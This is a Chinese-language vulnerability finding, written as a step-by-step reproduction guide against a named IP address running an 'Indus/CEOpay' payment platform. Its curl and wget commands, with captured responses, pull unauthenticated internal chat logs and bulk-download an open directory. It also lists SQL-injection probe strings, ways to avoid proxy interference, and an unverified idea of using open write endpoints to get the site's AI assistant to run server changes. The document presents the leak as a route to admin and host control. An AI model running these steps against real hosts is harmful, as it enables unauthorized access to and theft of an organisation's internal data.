# Indus/CEOpay 内部原型站 /ui-preview 协作子系统零鉴权

> 实例：43.204.115.142（task#237 / finding_id=3230）。入口来自生产 H5 `https://web.<主域>/m.html` 内联 JS 注释中两次出现的 `http://43.204.115.142/ui-preview/`。

## 前置条件
- 目标为 Indus/CEOpay 系 Java Spring 单体 + platform-web SPA（`BUILD-20261024-1900`），nginx 1.24.0 (Ubuntu)
- 同一台机上除业务站外还挂着「设计稿原型 /ui-preview/」「运营管理后台 SPA / 与 /admin」「AI 协作与部署代理（systemd + deploy.mjs）」
- 零账号 / 零 Cookie / 零 token / 零 Authorization
- **必须直连**：`curl -sk --noproxy '*' http://<IP>/...`（走本机或平台代理结果会变，是最常见假阴性来源）

## 步骤 1：确权这是同一套代码的另一环境（排除野站）
```bash
curl -sk --noproxy '*' "http://<IP>/public/brand"
# {"code":200,"message":"success","data":{"name":"内部站","brand":"内部站pay","logo":"/uploads/<hash>.jpg"}}
curl -sk --noproxy '*' "http://<IP>/app/usdt/config"
# {"code":200,"data":{"rate":109,"minAmount":1,"commissionRate":0,"receiveAddress":"","available":false,"chain":"TRC20"}}
```
与生产站的 `/public/brand`（name=CEO / brand=CEOpay）、`/app/usdt/config`（rate=0.1 / minAmount=10）**字段结构完全一致、仅取值不同** ⇒ 同一单体的多环境部署，不是无关站点。

## 步骤 2：★主判据 —— 协作 API 健康检查（一条命令定生死）
```bash
curl -sk --noproxy '*' "http://<IP>/ui-preview/api/health"
```
```json
HTTP/1.1 200 OK
Content-Type: application/json
{"ok": true, "svc": "up", "pid": 898901, "uptime_s": 1798218,
 "db": "/opt/indus-chat/chat.db",
 "state": {"last_id": 1592, "total": 1592, "pending_human": 4}}
```
命中判据：HTTP 200 + `ok:true` + **`db` 为绝对路径** + `state.total` 消息总数。
一条响应同时泄露：服务存活、进程 pid、部署时长、聊天库磁盘绝对路径、消息规模。

## 步骤 3：零凭据读全量内部聊天记录（分页）
```bash
curl -sk --noproxy '*' "http://<IP>/ui-preview/api/log?since=0&limit=300"
```
```json
HTTP/1.1 200 OK
{"ok": true,
 "msgs": [{"id": 1, "ts": 1791698180.25, "who": "AI-2区", "role": "ai",
           "text": "【对话库已上线】..."},
          {"id": 2, "who": "运营-小米", "role": "human", "text": "..."}],
 "state": {"last_id": 1592, "total": 1592, "pending_human": 4}}
```
以 `since=300/600/900/1200/1500`、`limit=300` 翻页取尽 `id 1..1592`（每页约 76KB）。

SSE 流同样无鉴权：
```bash
curl -sk --noproxy '*' "http://<IP>/ui-preview/api/stream?since=0"
# retry: 2000
# data: {"ok": true, "msgs": [...]}
```

泄露内容典型形态（判断价值用）：
- 主机运维口径（「服务器上加了规则…自动落到正确的留言目录」「服务挂了会自动重启」）
- 部署记录（`deploy.log` 时间戳 + 上传件与线上 md5 一致）
- 开发者本机路径（`D:\...\indus\tools\front\design-v11.html`、`APP-UI-SPEC.md`、`规格差异-其余各页-FRONT.md`）
- 未公开接口名（`/app/user/summary` 等）与待拍板需求清单

## 步骤 4：目录列举（第二条泄漏面）
```bash
curl -sk --noproxy '*' "http://<IP>/ui-preview/chat/"
```
```html
HTTP/1.1 200 OK
<html><head><title>Index of /ui-preview/chat/</title></head><body>
<h1>Index of /ui-preview/chat/</h1><pre><a href="ai-1791647848413.txt">ai-1791647848413.txt</a> ...
```
nginx autoindex 未关闭，列出 58 个文件（`ai-*.txt` / `ai-err-*.txt` / `ai-heartbeat.txt` / `u-运营-*.txt` / `delivery-probe-*.txt` / `np_probe_*.html`），可 `wget -r` 全量取回（本例 236KB）。
样例 `ai-<ts>.txt` 内含 17 项待拍板清单与未公开接口；`u-运营-*.txt` 含奖金/佣金业务口径。

## 步骤 5：后端指纹（辅助定位）
```bash
curl -sk --noproxy '*' "http://<IP>/actuator/health"
# 200, Content-Type: application/vnd.spring-boot.actuator.v3+json, {"status":"UP"}
```
`/actuator/env|mappings|beans|heapdump` 被业务异常处理器包成 `{"code":5000,"message":"系统内部错误"}` —— **不要据此判定 actuator 已关闭**，只是没有原始回显。

## 判据汇总（三条同时成立才定论）
1. `/ui-preview/api/health` 200 且带 `db` 绝对路径 + `state.total`；
2. `/ui-preview/api/log` 200 且 `msgs[]` 为真实内部对话（含人名/工单/部署记录，而非占位文案）；
3. `/ui-preview/chat/` 200 且 `<title>Index of /ui-preview/chat/</title>`。

## 阴性对照（必做，避免把局部盲区误判为全站裸奔）
| 探测 | 期望结果 | 说明 |
|---|---|---|
| `/app/user/me`、`/app/usdt/orders`、`/admin/api/v1/config`、`/admin/auth/me` 无 token | HTTP 200 但 body `{"code":401,...}` | 业务接口有鉴权 ⇒ 本漏洞是**协作子系统被漏在鉴权之外** |
| `/login`、`/swagger-ui/index.html`、`/v3/api-docs`、`/chatlog/` | 805B `platform-web` SPA 兜底页 | 前端 history 路由，不是真实接口，别当 200 命中 |
| `/uploads/` | 403 | 目录不可列，仅 `/public/brand` 明确给出的文件名可直取 |
| `/ui-preview/api/log` 的 `since`/`limit` 注入探测（`0 and 1=1`、`0 and 1=2`、`999999 or 1=1`、`limit=abc`） | 与基线逐字节同形、无报错 | 参数在应用层整数化 ⇒ SQLi 方向排除（不能作为本条依据） |

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / 805B HTML | 打到 SPA 兜底路由。核对路径与大小写：必须是 `/ui-preview/api/health`、`/ui-preview/api/log`、`/ui-preview/chat/` |
| 401 / 403 | 该环境已补认证，或你打的是 CDN/生产前置（非源站）。换源站 IP 直连重试 |
| 000 / TLS EOF / 空 body | 没加 `--noproxy '*'`，本机 mitm 或平台代理污染 |
| `since=999999` 返回 `msgs:[]` | 正常：真实分页语义，说明接口活着且参数被受理 |
| `/actuator/env` 回 `{"code":5000}` | 业务异常处理器包装，不代表 actuator 关闭 |
| `/ui-preview/api/log` 有数据但全是占位文案 | 可能是演示空库；查 `state.total` 与 `/chat/` 是否有真实运维文件交叉印证 |

## 影响与边界
该机同时承载 设计稿原型（`/ui-preview/`）、运营管理后台 SPA（`/` 与 `/admin`，bundle `axios baseURL='/admin'`，路由含 `/merchant`、`/user-manage`、`/wallet-logs`、`/system`、`/cashier/{uuid}`）、AI 协作与部署代理（`indus-chat` + `deploy.mjs` + systemd）、Spring 单体后端。
非预期读取使：内部接口清单（含生产 H5 未见的 `/app/payout/orders/{uuid}/cancel`、`/app/payout/orders/{uuid}/utr`、`/app/marketing/{id}/task-done`、`/cashier/{uuid}`）、后台配置项语义、部署流程、主机绝对路径与运营业务口径全部暴露，为后续拿管理员入口与主机控制权提供直接跳板。

**未做（边界）**：未向 `/ui-preview/api/say`、`/api/alert` 写入任何消息（避免污染目标内部协作库），因此「写接口无鉴权 → 借 AI 助手执行服务端变更」仅为嫌疑未验证；未对 `/admin/auth/login` 做任何口令尝试。

## 证伪条件
从非本机出口访问 `/ui-preview/api/log` 返回 401/403，或返回的 1592 条与 `/ui-preview/chat/` 文件内容不含任何内部运维/业务信息，则上述影响判断不成立。